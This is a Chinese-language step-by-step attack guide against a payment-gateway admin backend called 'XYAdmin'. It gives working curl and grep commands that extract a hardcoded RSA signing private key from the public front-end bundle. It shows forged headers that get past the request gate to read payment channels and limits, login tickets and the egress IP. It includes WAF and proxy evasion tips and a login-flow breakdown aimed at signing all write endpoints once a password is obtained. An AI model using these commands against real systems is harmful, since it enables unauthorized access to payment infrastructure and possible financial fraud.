# XYAdmin 支付网关后台：前端硬编码 RSA 私钥 + 伪头绕过「非法请求」闸门

## 适用/指纹
- 后台为 Vue/Vite SPA，接口前缀 `/prod-api`，登录页 bundle 形如 `/js/index.<hash>.js`、`/js/login.<hash>.js`。
- 所有**非 GET 请求**需 `_sign`（base64(RSA-SHA256(待签名串))），另带 `_nonce`，`x-nonce = MD5(_sign)`。
- 未带「五头」的请求返回 `{"code":500,"msg":"非法请求"}`。

## 前置条件
- 仅需能直连目标 HTTP(S)，无需任何账号/密钥。
- 私钥从公开 bundle 取得，签名可完全离线构造（无需服务端参与）。
- 出网若走 fake-ip/代理导致 DNS 劫持，加 `--noproxy '*'`；UA 用浏览器 UA 以免前置 WAF 拦裸 curl。

## STEP 1 取私钥（判定核心）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130'
# 先拿 index.html 找 bundle 名前缀
curl -s --noproxy '*' -A "$UA" https://TARGET/ | grep -oE '/js/(index|login)\.[A-Za-z0-9_\-]+\.js'
# 拉 main bundle 并提取私钥
curl -s --noproxy '*' -A "$UA" https://TARGET/js/index.<hash>.js -o idx.js
grep -oE 'BEGIN PRIVATE KEY[^"]{0,4000}' idx.js | head
# 形如：ue.getKey("-----BEGIN PRIVATE KEY-----\nMIIE...-----END PRIVATE KEY-----\n")
```
判据：把提取到的 PEM 反转义后写 priv.pem，`openssl pkey -in priv.pem -noout -text` 输出
`Private-Key: (2048 bit, 2 primes)`。签名实现原文（同 bundle 内）：
```js
const t = ue.getKey("<PEM>"),
      a = new ve.crypto.Signature({alg:"SHA256withRSA"});
a.init(t); a.updateString(e);
return _e(a.sign());   // _e = jsrsasign hextob64
```
⇒ 说明待签名串 `e` 由私钥签，服务端用同钥公钥验 `_sign`。**写请求签名能力 100% 落到任意访客手里。**

## STEP 2 五伪头绕过「非法请求」闸门（匿名只读面）
固定头：
```
Visitorid: <任意 32 位 [0-9A-Za-z] 随机串>
Scheme: https:
Timestamp: <毫秒时间戳，Date.now()>
Referer: https://TARGET/
Origin:  https://TARGET/
```
```bash
curl -s --noproxy '*' -A "$UA" https://TARGET/prod-api/public/getPayment \
  -H "Visitorid: $(openssl rand -hex 16)" -H 'Scheme: https:' \
  -H "Timestamp: $(date +%s%3N)" -H "Referer: https://TARGET/" -H "Origin: https://TARGET/"
```
判据：
- 无头 → `{"code":500,"msg":"非法请求"}`；五头齐 → 200 返回通道数组，每条含 `pay_id/pay_name/pay_type/need_auth/limit_config`（如 `{"max":50000,"min":1}`）。
- 其他确认可读面（同五头）：`GET /prod-api/login/ticket` → `{"data":{"ticket":"<32hex>","expireIn":120}}`（每次可刷新票据）；`GET /prod-api/public/getNotice` → 公告正文；`GET /prod-api/` → `{"data":{"value":"<我方出口IP>"}}`（IP 回显）。
- **负控（必做）**：`GET /prod-api/aclist/whiteip/getList`、`/prod-api/system/config/getList` → 401 `请重新登录`。证明闸门只挡「前端指纹头」，非鉴权绕过。

## STEP 3 登录契约（为拿口令铺路；有口令后即可用泄露私钥签名全写面）
- 登录字段：`{username, password, googleCode, uuid}`。
- 请求流程：先 `GET /prod-api/login/ticket` 取票据；前端计算 `safeStr = MD5(String(Math.floor(Date.now()/1000)))`；URL 路径 = `/login/` + `MD5(lowercase(reverse(concat(所有字段值)))+"@")`；header 带 `Login-Ticket: <ticket>`。
- 图片验证码：GET，带 header `Verifycode-Uuid`，回 `{base64Img, verifyCodeUuid}`（OCR 可解）。
- 人机验证：Cloudflare Turnstile，sitekey 由 `GET /prod-api/params?params=systemName,verifyHuman` 下发。
- 缺口：当前无后台口令/Google 2FA 码；拿到口令 + 过 Turnstile 后，用 STEP1 私钥按服务端待签名串顺序签 `_sign`（`_nonce` 同步 = MD5(_sign)）即可合法调用全部写接口（aclist 白/黑名单、bills、system）。

## 失败常见原因
- 只带 3/4 头（缺 Referer 或 Origin）→ 仍回「非法请求」；必须五头齐全。
- Timestamp 过旧/非毫秒 → 被判非法；每次现取 `date +%s%3N`。
- Visitorid 非 32 位或含特殊字符 → 闸门拒。
- 走本机代理致 DNS fake-ip → 需 `--noproxy '*'`。
- 误判为「鉴权绕过」：无 Cookie 时所有业务 CRUD 仍 401，别把伪头当登录态。

## 结论性质
high：签名密钥（RSA 私钥）泄露 + 非预期读（通道限额/票据/出口 IP），并为登录验证铺路；单独不构成直接资金下发，需配合后台口令 + Turnstile。